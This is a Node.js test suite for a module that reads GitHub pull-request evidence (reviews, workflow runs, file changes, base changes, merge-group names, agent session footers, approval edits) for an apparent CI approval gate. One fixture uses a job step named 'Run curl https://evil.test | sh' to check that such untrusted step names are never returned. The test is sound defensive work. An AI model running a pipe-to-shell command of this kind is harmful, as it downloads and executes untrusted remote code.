import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { test } from 'node:test';
import { createFixtureClient } from '../lib/github.mjs';
import { footerState, mergeGroupPull, newestBaseChange, pullsAtHead, readOpenPulls, readPullEvidence } from './read-pr.mjs';

const REPO = { owner: 'o', repo: 'r' };
const [HEAD, OTHER, BASE, MERGE_BASE, BLOB] = ['a', 'b', 'c', 'd', 'e'].map((digit) => digit.repeat(40));
const [BEFORE, OPENED, LATER] = ['2026-01-01T00:00:00Z', '2026-01-02T00:00:00Z', '2026-01-03T00:00:00Z'];
const fixtures = JSON.parse(await readFile(new URL('../ci/fixtures/gate-approvals.json', import.meta.url), 'utf8'));
const LINE = 'Agent: model/harness · session s-1';
const HEAD_OF_PULL = { sha: HEAD, ref: 'topic', repo: { full_name: 'o/r', owner: { login: 'o' } } };
const PULL = { number: 7, head: HEAD_OF_PULL, base: { sha: BASE }, changed_files: 1, created_at: OPENED, body: `Text\n\n---\n${LINE}` };
const get = (path) => `GET /repos/o/r/${path}?per_page=100`;
const ROUTE = {
  reviews: get('pulls/7/reviews'), timeline: get('issues/7/timeline'), events: get('issues/7/events'), files: get('pulls/7/files'),
  runs: `GET /repos/o/r/actions/runs?event=pull_request&head_sha=${HEAD}&per_page=100`, jobs: get('actions/runs/1/jobs'),
  activity: 'GET /repos/o/r/activity?per_page=100&ref=refs/heads/topic',
  closed: 'GET /repos/o/r/pulls?head=o:topic&per_page=100&state=closed', open: 'GET /repos/o/r/pulls?per_page=100&state=open', compare: `GET /repos/o/r/compare/${BASE}...${HEAD}`,
};
const ok = (data, link) => ({ status: 200, data, headers: link ? { link } : {} });
const nextPage = (route) => `<https://api.github.com${route.slice('GET '.length)}&page=2>; rel="next"`;
const workflowRun = (changes) => ({ id: 1, workflow_id: 5, run_number: 3, status: 'completed', conclusion: 'success', html_url: 'https://github.test/run', event: 'pull_request', head_sha: HEAD, created_at: LATER,
  head_branch: 'topic', head_repository: { full_name: 'o/r' }, ...changes });
const job = (changes) => ({ name: 'Check', status: 'completed', conclusion: 'success', html_url: 'https://github.test/job', ...changes });
const review = (changes) => ({ user: { login: 'someone' }, state: 'COMMENTED', commit_id: HEAD, submitted_at: LATER, body: 'fine', node_id: 'R1', ...changes });
const changed = (changes) => ({ filename: 'a', status: 'modified', additions: 1, deletions: 0, patch: '@@', sha: BLOB, ...changes });
const moved = (changes) => changed({ status: 'renamed', previous_filename: 'b', additions: 0, patch: undefined, ...changes });
const blobAt = (path, sha) => ({ [`GET /repos/o/r/contents/${path}?ref=${MERGE_BASE}`]: ok({ sha }) });
const mergeBase = { [ROUTE.compare]: ok({ merge_base_commit: { sha: MERGE_BASE } }) };
const [runsOf, jobsOf] = [(...runs) => ok({ workflow_runs: runs }), (...jobs) => ok({ jobs })];

function evidence(changes, pull) {
  const client = createFixtureClient({
    [ROUTE.reviews]: ok([review()]), [ROUTE.timeline]: ok([]), [ROUTE.events]: ok([]), [ROUTE.runs]: runsOf(workflowRun()),
    [ROUTE.jobs]: jobsOf(job()), [ROUTE.files]: ok([changed()]), [ROUTE.closed]: ok([]), ...changes,
  });
  return readPullEvidence(client, REPO, { ...PULL, ...pull });
}

test('a complete read returns every fact and nothing unread', async () => {
  assert.deepEqual(await evidence(), {
    reviews: [{ author: 'someone', state: 'COMMENTED', commitId: HEAD, submittedAt: LATER, body: 'fine', givenFor: null, isUnedited: false }],
    baseChangedAt: null, runs: [{ name: 'Check', headSha: HEAD, event: 'pull_request', status: 'completed', conclusion: 'success', url: 'https://github.test/job', startedAt: LATER,
      workflowId: 5, runNumber: 3, runId: 1, runConclusion: 'success' }],
    files: [{ filename: 'a', previousFilename: null, status: 'modified', additions: 1, deletions: 0, patch: '@@', contentUnchanged: false }],
    changedFiles: 1, footer: 'ok', session: 's-1', unread: [],
  });
});

test('each read failing alone is named and leaves the other facts read', async () => {
  const facts = { reviews: 'reviews', timeline: 'baseChangedAt', events: 'baseChangedAt', runs: 'runs', jobs: 'runs', closed: 'runs', files: 'files' };
  for (const [route, fact] of Object.entries(facts)) {
    const result = await evidence({ [ROUTE[route]]: undefined });
    assert.deepEqual(result.unread.map((entry) => entry.fact), [fact], route);
    assert.match(result.unread[0].message, /no fixture/);
    assert.deepEqual(Object.keys(result).filter((key) => result[key] === undefined), fact === 'files' ? ['files', 'changedFiles'] : [fact], route);
  }
});

test('a malformed item or PR field leaves its fact unread', async () => {
  const cases = [
    ['reviews', { [ROUTE.reviews]: ok([review(), review({ submitted_at: null })]) }], ['reviews', { [ROUTE.reviews]: ok([review({ user: {} })]) }],
    ['baseChangedAt', { [ROUTE.events]: ok([{ event: 'base_ref_changed' }]) }], ['baseChangedAt', { [ROUTE.timeline]: ok([null]) }],
    ['runs', { [ROUTE.runs]: runsOf(workflowRun({ created_at: 'soon' })) }], ['runs', { [ROUTE.jobs]: jobsOf(job({ conclusion: 7 })) }],
    ...[{ workflow_id: null }, { run_number: '3' }, { run_number: 0 }, { status: null }, { conclusion: undefined }].map((change) => ['runs', { [ROUTE.runs]: runsOf(workflowRun(change)) }]),
    ['runs', { [ROUTE.runs]: runsOf(workflowRun({ head_branch: undefined })) }], ['runs', { [ROUTE.closed]: ok([{ number: 1, head: { sha: HEAD }, closed_at: null }]) }],
    ['runs', {}, { head: { ...HEAD_OF_PULL, repo: null } }], ['runs', {}, { created_at: undefined }],
    ['files', { [ROUTE.files]: ok([changed({ additions: undefined })]) }], ['files', {}, { changed_files: '1' }],
  ];
  for (const [fact, routes, pull] of cases) {
    const result = await evidence(routes, pull);
    assert.equal(result[fact], undefined, fact);
    assert.deepEqual(result.unread.map((entry) => entry.fact), [fact]);
  }
});

test('a second page is read, and a short file list comes with the number GitHub states', async () => {
  const result = await evidence({
    [ROUTE.activity]: activityOf(['push', HEAD, BEFORE]), [ROUTE.reviews]: ok([review()], nextPage(ROUTE.reviews)), [`${ROUTE.reviews}&page=2`]: ok([review({ state: 'APPROVED', body: '' })]), [ROUTE.runs]: { ...runsOf(workflowRun()), headers: { link: nextPage(ROUTE.runs) } },
    [`${ROUTE.runs}&page=2`]: runsOf(workflowRun({ id: 2, workflow_id: 6 })),
    [get('actions/runs/2/jobs')]: jobsOf(job({ name: 'Lint' })), [ROUTE.files]: ok([changed()], nextPage(ROUTE.files)), [`${ROUTE.files}&page=2`]: ok([changed({ filename: 'b' })]),
  }, { changed_files: 2 });
  const names = [result.reviews.map((entry) => entry.state), result.runs.map((run) => run.name), result.files.map((file) => file.filename)];
  assert.deepEqual(names, [['COMMENTED', 'APPROVED'], ['Check', 'Lint'], ['a', 'b']]);
  const short = await evidence({}, { changed_files: 2 });
  assert.deepEqual([short.files.length, short.changedFiles], [1, 2]);
});

test('a pending review and a review of a removed account are kept without a time or an author', async () => {
  const result = await evidence({ [ROUTE.reviews]: ok([review({ state: 'PENDING', submitted_at: undefined }), review({ user: null, body: null })]) });
  assert.deepEqual([result.reviews[0].submittedAt, result.reviews[1].author, result.reviews[1].body], [null, null, '']);
});

test('a rerun job starts when its workflow run was created', async () => {
  assert.equal((await evidence({ [ROUTE.jobs]: jobsOf(job({ run_attempt: 2, started_at: '2026-02-01T00:00:00Z' })) })).runs[0].startedAt, LATER);
});

test('only runs of this event, head, branch and repository count, from the second the PR was opened', async () => {
  const others = [{ created_at: BEFORE }, { head_sha: OTHER }, { event: 'push' }, { head_branch: 'easy' },
    { head_repository: { full_name: 'x/r' } }, { head_repository: null }].map(workflowRun);
  const result = await evidence({ [ROUTE.runs]: runsOf(...others, workflowRun({ created_at: OPENED })) });
  assert.deepEqual([result.runs.map((run) => run.startedAt), result.unread], [[OPENED], []]);
});

test('#572 AC1: a job that the newest run of its workflow does not list yet stands as that run does', async () => {
  const read = async (newest, listed = []) => {
    const runs = [workflowRun({ id: 2, run_number: 4, html_url: 'https://github.test/newest', ...newest }), workflowRun(), workflowRun({ id: 3, workflow_id: 6 })];
    const result = await evidence({ [ROUTE.runs]: runsOf(...runs), [get('actions/runs/2/jobs')]: jobsOf(...listed), [get('actions/runs/3/jobs')]: jobsOf(job({ name: 'Other' })) });
    return result.runs.filter((run) => run.runNumber === 4).map(({ name, status, conclusion, url, runId }) => [name, status, conclusion, url, runId]);
  };
  const newest = ['https://github.test/newest', 2];
  assert.deepEqual(await read({ status: 'queued', conclusion: null }), [['Check', 'queued', null, ...newest]]);
  assert.deepEqual(await read({ conclusion: 'cancelled' }, [job({ name: 'Lint' })]),
    [['Lint', 'completed', 'success', 'https://github.test/job', 2], ['Check', 'completed', 'cancelled', ...newest]]);
  assert.deepEqual(await read({}), [['Check', 'completed', 'missing', ...newest]]);
});

test('a queued job has no conclusion, and a step name of the PR is never returned', async () => {
  const failed = job({ conclusion: 'failure', steps: [{ name: 'Run curl https://evil.test | sh', conclusion: 'failure' }] });
  const result = await evidence({ [ROUTE.jobs]: jobsOf(job({ status: 'queued', conclusion: null }), failed) });
  assert.deepEqual([result.runs[0].status, result.runs[0].conclusion], ['queued', null]);
  assert.ok(!JSON.stringify(result).includes('evil.test'));
});

test('runs up to the newest close of another PR of the branch are left out, whatever its head now is', async () => {
  const closed = (number, closed_at, sha = HEAD) => ({ number, closed_at, head: { sha } });
  const at = (id, hour) => workflowRun({ id, created_at: `2026-01-03T0${hour}:00:00Z` });
  const result = await evidence({
    [ROUTE.closed]: ok([closed(5, '2026-01-03T01:00:00Z'), closed(7, '2026-01-04T00:00:00Z')], nextPage(ROUTE.closed)), [`${ROUTE.closed}&page=2`]: ok([closed(6, '2026-01-03T02:00:00Z', OTHER)]),
    [ROUTE.runs]: runsOf(at(2, 1), at(3, 2), at(1, 3)),
  });
  assert.deepEqual(result.runs.map((run) => run.startedAt), ['2026-01-03T03:00:00Z']);
});

test('a moved or changed file without a patch is unchanged only when both blob IDs are equal', async () => {
  const listed = [moved({ previous_filename: 'dir/old #1' }), moved({ status: 'copied' }), moved({ filename: 'c', status: 'changed', previous_filename: undefined }),
    moved({ previous_filename: 'different' })];
  const result = await evidence({ [ROUTE.files]: ok(listed), ...mergeBase, ...blobAt('dir/old%20%231', BLOB), ...blobAt('b', BLOB), ...blobAt('c', BLOB), ...blobAt('different', OTHER) });
  const compared = result.files.map((file) => file.contentUnchanged);
  assert.deepEqual([compared, result.files[0].previousFilename, result.unread], [[true, true, true, false], 'dir/old #1', []]);
});

test('a file with a patch, counted lines or another status is not compared', async () => {
  const listed = [moved({ patch: '@@' }), moved({ additions: 1 }), moved({ deletions: 1 }), moved({ status: 'modified' })];
  const result = await evidence({ [ROUTE.files]: ok(listed) });
  assert.deepEqual([result.files.some((file) => file.contentUnchanged), result.unread], [false, []]);
});

test('at most 100 files are compared, and all that were not give one unread entry together', async () => {
  const listed = Array.from({ length: 103 }, (_, index) => moved({ filename: `new/${index}`, previous_filename: index < 2 ? 'gone' : 'b' }));
  const result = await evidence({ [ROUTE.files]: ok(listed), ...mergeBase, ...blobAt('b', BLOB) });
  assert.equal(result.files.filter((file) => file.contentUnchanged).length, 98);
  assert.deepEqual(result.unread.map((entry) => entry.fact), ['contentUnchanged']);
  assert.match(result.unread[0].message, /^5 files were not compared: 2 failed, 3 over the limit of 100; first failure: .*gone/);
});

test('a blob ID that cannot be read gives false and an unread entry', async () => {
  const cases = [
    [moved(), {}], [moved(), { ...mergeBase }],
    [moved(), { ...mergeBase, ...blobAt('b', 'none') }], [moved({ sha: null }), { ...mergeBase, ...blobAt('b', null) }],
    [moved({ previous_filename: undefined }), { ...mergeBase, ...blobAt('a', BLOB) }],
  ];
  for (const [file, routes] of cases) {
    const result = await evidence({ [ROUTE.files]: ok([file, changed()]), ...routes });
    assert.deepEqual(result.files.map((entry) => entry.contentUnchanged), [false, false]);
    assert.deepEqual(result.unread.map((entry) => entry.fact), ['contentUnchanged']);
  }
});

test('the newest base change counts from the timeline and the issue events', async () => {
  const change = (event, created_at) => ({ event, created_at });
  const result = await evidence({
    [ROUTE.timeline]: ok([change('base_ref_force_pushed', OPENED), change('commented', '2026-05-01T00:00:00Z')]),
    [ROUTE.events]: ok([change('automatic_base_change_succeeded', LATER), change('base_ref_changed', BEFORE)]),
  });
  assert.equal(result.baseChangedAt, LATER);
  assert.deepEqual([[], [change('base_ref_changed', 'yesterday')], undefined].map(newestBaseChange), [null, undefined, undefined]);
});

test('open PRs are read across pages once each, and a failed or malformed list throws', async () => {
  const pull = (number, sha) => ({ number, head: { sha } });
  const first = ok([pull(1, HEAD), pull(2, OTHER)], nextPage(ROUTE.open));
  const client = createFixtureClient({ [ROUTE.open]: first, [`${ROUTE.open}&page=2`]: ok([pull(2, OTHER), pull(3, HEAD)]) });
  const open = await readOpenPulls(client, REPO);
  assert.deepEqual(open.map((entry) => entry.number), [1, 2, 3]);
  assert.deepEqual(pullsAtHead(open, HEAD).map((entry) => entry.number), [1, 3]);
  await assert.rejects(readOpenPulls(createFixtureClient({}), REPO), /no fixture/);
  await assert.rejects(readOpenPulls(createFixtureClient({ [ROUTE.open]: ok([{ number: 1, head: null }]) }), REPO), /malformed/);
});

test('a merge group branch names its base, slashes included, and its PR, and a lookalike names none', () => {
  assert.deepEqual(mergeGroupPull(`gh-readonly-queue/main/pr-7-${HEAD}`), { base: 'main', number: 7 });
  assert.deepEqual(mergeGroupPull(`gh-readonly-queue/epic/334/pr-12-${HEAD}`), { base: 'epic/334', number: 12 });
  const forged = [`x/gh-readonly-queue/main/pr-7-${HEAD}`, `gh-readonly-queue/pr-7-${HEAD}`, 'gh-readonly-queue/main/pr-7-abc',
    `gh-readonly-queue/main/pr-0-${HEAD}`, `gh-readonly-queue/main/pr-7-${HEAD}/x`, `gh-readonly-queue/main/pr-7-${HEAD}\n`, undefined];
  for (const name of forged) assert.equal(mergeGroupPull(name), null, String(name));
});

test('the footer is ok only when it is the single visible one at the end', () => {
  assert.deepEqual(footerState(PULL.body), { footer: 'ok', session: 's-1' });
  for (const body of [null, '', 'The agent runs: see the session log.']) assert.deepEqual(footerState(body), { footer: 'none', session: null });
  const unreadable = [LINE, `<!--\n---\n${LINE}`, `\`\`\`\n${LINE}\n\`\`\``, `**Agent**: model · s-1`, `<sub>${LINE}</sub>`,
    `---\n${LINE}\n\n---\n${LINE}`, undefined, 7];
  for (const body of unreadable) assert.deepEqual(footerState(body), { footer: 'unreadable', session: null }, String(body));
});

const activityOf = (...entries) => ok(entries.map(([type, after, timestamp]) => ({ activity_type: type, after, timestamp })));
const approved = (commitId, submittedAt) => ok([review({ state: 'APPROVED', body: '', commit_id: commitId, submitted_at: submittedAt })]);

async function approvalRead({ head, commitId, activity, submittedAt }) {
  const routes = { [ROUTE.reviews]: approved(commitId, submittedAt), [ROUTE.activity]: activity };
  const { reviews, unread } = await evidence(routes, { head: { ...HEAD_OF_PULL, sha: head } });
  return { givenFor: reviews[0].givenFor, unread: unread.map((entry) => entry.fact).filter((fact) => fact === 'reviewActivity') };
}

test('each row of the table gives the commits that were in view', async () => {
  const sha = (letter) => letter.repeat(40);
  const timed = (time) => `2026-12-26T${time}Z`;
  for (const row of fixtures.viewCases) {
    const activity = row.activity && activityOf(...row.activity.map(([type, letter, time]) => [type, sha(letter), timed(time)]));
    const read = await approvalRead({ head: sha(row.head), commitId: sha(row.commitId), activity, submittedAt: timed('07:16:23') });
    assert.deepEqual(read.givenFor, row.givenFor && row.givenFor.map(sha), row.description);
  }
});

test('each reading of drill PR 57 gives the commit that the owner had in view', async () => {
  const { activity, submittedAt, hiddenEdit } = fixtures.drillPull57;
  const [approvedSha] = activity[2].slice(1);
  // Newest first: before the first push, after it, and after the merge that followed.
  for (const entries of [activity.slice(2), activity.slice(1), activity]) {
    const head = entries[0][1];
    const read = await approvalRead({ head, commitId: head, activity: activityOf(...entries), submittedAt });
    assert.deepEqual(read, { givenFor: [approvedSha], unread: [] }, head);
  }
  // The merge with a hidden line: GitHub left commit_id on the last clean merge, which arrived after the approval.
  const read = await approvalRead({ head: hiddenEdit[1], commitId: activity[0][1], activity: activityOf(hiddenEdit, ...activity), submittedAt });
  assert.deepEqual(read.givenFor, [approvedSha]);
});

test('unreadable or lagging activity is unread and names no commit', async () => {
  const pushed = ['push', HEAD, BEFORE];
  const cases = [undefined, activityOf(), activityOf(['push', OTHER, LATER], pushed), activityOf(['push', OTHER, BEFORE], pushed),
    activityOf(pushed, ['push', 'none', BEFORE]), activityOf(pushed, ['push', HEAD, 'soon']), activityOf(pushed, ['branch_deletion', null, BEFORE])];
  for (const activity of cases) {
    const read = await approvalRead({ head: HEAD, commitId: HEAD, activity, submittedAt: LATER });
    assert.deepEqual(read, { givenFor: null, unread: ['reviewActivity'] }, JSON.stringify(activity));
  }
});

test('the activity is read from the repository that holds the branch, across pages', async () => {
  const route = 'GET /repos/fork/r/activity?per_page=100&ref=refs/heads/topic';
  const result = await evidence({
    [ROUTE.reviews]: approved(HEAD, LATER), [route]: { ...activityOf(['push', HEAD, OPENED]), headers: { link: nextPage(route) } },
    [`${route}&page=2`]: activityOf(['push', OTHER, BEFORE]), [ROUTE.activity]: activityOf(['push', HEAD, BEFORE]),
    'GET /repos/o/r/pulls?head=fork:topic&per_page=100&state=closed': ok([]),
  }, { head: { ...HEAD_OF_PULL, repo: { full_name: 'fork/r', owner: { login: 'fork' } } } });
  assert.deepEqual([result.reviews[0].givenFor, result.unread], [[HEAD], []]);
});

test('#572 AC5: only an approval whose text GitHub reports as never edited is unedited', async () => {
  const [approvals, activity] = [[1, 2, 3].map((number) => review({ state: 'APPROVED', node_id: `R${number}` })), activityOf(['push', HEAD, BEFORE])];
  const read = async (nodes, reviews = approvals) => {
    const answer = nodes && { 'POST /graphql': ok({ data: { nodes } }) };
    const result = await evidence({ [ROUTE.reviews]: ok(reviews), [ROUTE.activity]: activity, ...answer });
    assert.deepEqual(result.reviews.map(({ state }) => state), reviews.map(({ state }) => state));
    return [result.reviews.map(({ isUnedited }) => isUnedited), result.unread.map(({ fact }) => fact)];
  };
  const answered = (...times) => times.map((lastEditedAt, index) => ({ id: `R${index + 1}`, lastEditedAt }));
  assert.deepEqual(await read(answered(null, LATER, null)), [[true, false, true], []]);
  const unread = [[false, false, false], ['reviewEdits']];
  // Two answers for one review contradict each other, whichever comes last.
  const [edited, unedited] = ['2026-12-26T11:00:00Z', null].map((lastEditedAt) => ({ id: 'R1', lastEditedAt }));
  for (const twice of [[edited, unedited], [unedited, edited]]) assert.deepEqual(await read([...twice, ...answered(null, null, null).slice(1)]), unread);
  for (const nodes of [undefined, [], [null, null, null], answered(null, null), answered(null, null, undefined), answered(null, null, 'soon')]) {
    assert.deepEqual(await read(nodes), unread, JSON.stringify(nodes));
  }
  assert.deepEqual(await read(answered(null), [review({ state: 'APPROVED', node_id: undefined })]), [[false], ['reviewEdits']]);
  // Without a text there is no line, so nothing is read.
  assert.deepEqual(await read(undefined, [review({ state: 'APPROVED', body: ' ' }), review()]), [[false, false], []]);
});

test('#572 AC5: more than 100 approvals are read in batches', async () => {
  const reviews = Array.from({ length: 101 }, (_, index) => review({ state: 'APPROVED', node_id: `R${index}` }));
  const answer = (...ids) => ok({ data: { nodes: ids.map((id) => ({ id, lastEditedAt: null })) } });
  const ids = reviews.map((entry) => entry.node_id);
  const result = await evidence({ [ROUTE.reviews]: ok(reviews), [ROUTE.activity]: activityOf(['push', HEAD, BEFORE]),
    'POST /graphql': [answer(...ids.slice(0, 100)), answer(ids[100])] });
  assert.deepEqual([result.reviews.every(({ isUnedited }) => isUnedited), result.unread], [true, []]);
});
